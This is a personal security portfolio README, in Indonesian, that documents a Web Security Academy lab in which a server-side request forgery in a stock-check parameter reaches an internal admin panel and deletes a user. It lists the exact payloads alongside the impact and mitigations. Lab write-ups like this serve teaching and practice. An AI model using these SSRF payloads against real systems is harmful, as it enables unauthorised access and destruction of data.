# 🛡️ Cyber Security Portfolio - Seven

## 👋 About Me

Halo, gue Seven. Fokus gue di Cyber Security, khususnya Offensive Security & Pentesting.
Portfolio ini berisi dokumentasi praktik eksploitasi vulnerability dari lab seperti Web Security Academy.

---

## 🧰 Skills

* Web Application Security Testing
* Vulnerability Assessment
* Exploitation (SSRF, dll)
* Burp Suite (Proxy, Repeater, Intruder)

---

# 🔥 Project 1 — SSRF: Access Internal Admin Panel

## 🎯 Objective

Mengeksploitasi SSRF untuk mengakses admin internal dan menghapus user.

---

## 🔍 Reconnaissance

Ditemukan endpoint:

```http
POST /product/stock
```

Parameter:

```http
stockApi=http://stock.weliketoshop.net/
```

👉 Parameter ini bisa dimanipulasi → indikasi SSRF

---

## 💥 Exploitation

### 1. Akses internal admin

```http
stockApi=http://localhost/admin
```

👉 Berhasil membuka admin panel

---

### 2. Identify endpoint

```http
/admin/delete?username=carlos
```

---

### 3. Delete user

```http
stockApi=http://localhost/admin/delete?username=carlos
```

👉 User berhasil dihapus

---

## 🔓 Impact

* Akses admin internal
* Eksekusi aksi sensitif tanpa auth
* Potensi data leakage & privilege escalation

---

## 🔐 Mitigation

* Validasi URL input
* Block localhost & internal IP
* Gunakan whitelist domain

---

## 🧠 Lessons Learned

* SSRF bisa jadi entry ke internal system
* Jangan cuma test external endpoint
* Burp sangat powerful untuk eksploitasi

---

## 🏁 Result

✅ SSRF exploited
✅ Admin panel accessed
✅ User deleted

---
